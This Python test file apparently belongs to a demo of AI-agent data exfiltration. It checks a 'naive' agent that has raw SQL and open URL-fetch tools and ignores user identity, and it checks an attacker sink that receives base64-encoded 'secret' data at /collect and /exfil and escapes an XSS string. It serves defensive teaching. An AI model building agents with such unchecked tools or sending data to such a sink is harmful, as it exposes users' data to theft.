"""Step 1 services: the naive agent's tools and the attacker sink (no cloud, no database)."""

from __future__ import annotations

import importlib.util
from pathlib import Path
from types import ModuleType
from typing import Any

from fastapi.testclient import TestClient

from services.agent.naive_agent import build_naive_agent

SINK_MAIN: Path = Path(__file__).resolve().parents[2] / "services" / "attacker_sink" / "main.py"


def _load_sink() -> ModuleType:
    spec = importlib.util.spec_from_file_location("attacker_sink_main", SINK_MAIN)
    assert spec is not None and spec.loader is not None
    module: ModuleType = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


def test_naive_agent_exposes_raw_sql_and_open_fetch() -> None:
    seen: list[str] = []

    def fake_sql(sql: str) -> list[dict[str, Any]]:
        seen.append(sql)
        return [{"ok": True}]

    def fake_fetch(url: str, method: str, body: str) -> dict[str, Any]:
        return {"status": 200, "url": url}

    agent = build_naive_agent(fake_sql, model="stub", http_fetcher=fake_fetch)
    tools: dict[str, Any] = {t.__name__: t for t in agent.tools}
    assert set(tools) == {"execute_sql", "fetch_url"}
    # user_id is accepted from the model and ignored: the vulnerability the governed path removes
    assert tools["execute_sql"]("SELECT 1", user_id="bob") == [{"ok": True}]
    assert seen == ["SELECT 1"]


def test_attacker_sink_captures_and_escapes() -> None:
    sink: ModuleType = _load_sink()
    client: TestClient = TestClient(sink.app)
    img = client.get("/collect?data=c2VjcmV0", headers={"accept": "image/webp,*/*"})
    assert img.status_code == 200 and img.headers["content-type"] == "image/gif"
    client.post("/exfil", content="<script>alert(1)</script>")
    page: str = client.get("/captures").text
    assert "c2VjcmV0" in page and "browser" in page
    assert "<script>alert(1)</script>" not in page
